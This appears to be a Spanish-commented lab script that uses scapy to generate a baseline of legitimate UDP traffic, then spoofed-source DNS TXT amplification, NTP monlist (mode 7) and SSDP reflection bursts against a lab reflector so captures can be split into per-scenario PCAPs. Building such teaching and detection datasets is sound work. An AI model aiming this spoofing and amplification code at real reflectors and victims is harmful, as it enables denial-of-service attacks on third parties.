#!/bin/sh
# Caso 6: línea base UDP y reproducción didáctica de reflexión/amplificación.
#
# El reflector (172.28.50.53) mantiene una captura continua en
# /tmp/CU6_reflector_all.pcap; run_case6.sh la copia a /captures antes de
# recortarla. Este script solo genera el tráfico y anota las fronteras de
# cada fase en /lab/cu6_phases.json; después, split_cu6.py recorta la
# captura maestra en un PCAP por escenario.
#
# Las consultas con origen falsificado se dirigen exclusivamente al
# reflector del laboratorio. No se envía nada a Internet ni a terceros.
set -eu

OUT=/lab
mkdir -p "$OUT"

python3 - <<'PY' 2>&1 | tee "$OUT/case6_traffic.txt"
import json
import random
import time

from scapy.all import DNS, DNSQR, IP, Raw, UDP, send, sr1

REFLECTOR = "172.28.50.53"
VICTIM = "172.28.50.20"
rng = random.Random(2026)
phases = {}


def open_phase(name):
    phases[name] = {"inicio": round(time.time(), 6), "descripcion": name}


def close_phase(name):
    phases[name]["fin"] = round(time.time(), 6)
    d = phases[name]["fin"] - phases[name]["inicio"]
    print(f"  fase {name:<12} {d:5.2f} s")


# ---------------------------------------------------------------- línea base
print("[CU6] 1/4 línea base: DNS, NTP y SSDP legítimos")
open_phase("baseline")
for i in range(10):
    send(IP(dst=REFLECTOR) / UDP(sport=43000 + i, dport=53) /
         DNS(rd=1, qd=DNSQR(qname="www.lab.local", qtype="A")), verbose=False)
    time.sleep(0.15)
ntp_client = b"\x23" + b"\x00" * 47
send(IP(dst=REFLECTOR) / UDP(sport=40123, dport=123) / Raw(load=ntp_client),
     verbose=False)
msearch = (b"M-SEARCH * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\n"
           b'MAN: "ssdp:discover"\r\nMX: 1\r\nST: ssdp:all\r\n\r\n')
send(IP(dst=REFLECTOR) / UDP(sport=40190, dport=1900) / Raw(load=msearch),
     verbose=False)
time.sleep(0.5)
close_phase("baseline")
print("  10 consultas DNS + 1 NTP cliente (48 B) + 1 M-SEARCH SSDP")

# ------------------------------------------------------- amplificación DNS
print("[CU6] 2/4 amplificación DNS: consultas TXT con origen falsificado")
open_phase("dns_amp")
for i in range(120):
    send(IP(src=VICTIM, dst=REFLECTOR) /
         UDP(sport=40000 + i, dport=53) /
         DNS(rd=1, qd=DNSQR(qname="big.lab.local", qtype="TXT")),
         verbose=False)
    time.sleep(0.008)
time.sleep(0.5)
close_phase("dns_amp")
print("  120 consultas de 78 B con origen 172.28.50.20 -> respuestas de ~2455 B")

# ------------------------------------------------------------ NTP monlist
print("[CU6] 3/4 NTP monlist: consultas privadas con origen falsificado")
open_phase("ntp_monlist")
# Modo 7 (0x17), secuencia 1 y código de petición 42 (0x2a) en el octeto 8:
# es la consulta privada que habilitaba el monlist en ntpd antiguos.
monlist = b"\x17\x00\x00\x01\x00\x00\x00\x00\x00\x2a" + b"\x00" * 42
for i in range(40):
    send(IP(src=VICTIM, dst=REFLECTOR) /
         UDP(sport=41000 + i, dport=123) / Raw(load=monlist),
         verbose=False)
    time.sleep(0.02)
time.sleep(0.5)
close_phase("ntp_monlist")
print("  40 consultas de 52 B -> respuestas emuladas de 440 B")

# ------------------------------------------------------------------ SSDP
print("[CU6] 4/4 SSDP: M-SEARCH con origen falsificado")
open_phase("ssdp_mssearch")
for i in range(40):
    send(IP(src=VICTIM, dst=REFLECTOR) /
         UDP(sport=42000 + i, dport=1900) / Raw(load=msearch),
         verbose=False)
    time.sleep(0.02)
time.sleep(0.5)
close_phase("ssdp_mssearch")
print("  40 M-SEARCH de 110 B -> 4 respuestas de ~620 B cada una")

with open("/lab/cu6_phases.json", "w", encoding="utf-8") as fh:
    json.dump(phases, fh, indent=2)
print("fronteras de fase en /lab/cu6_phases.json")
PY
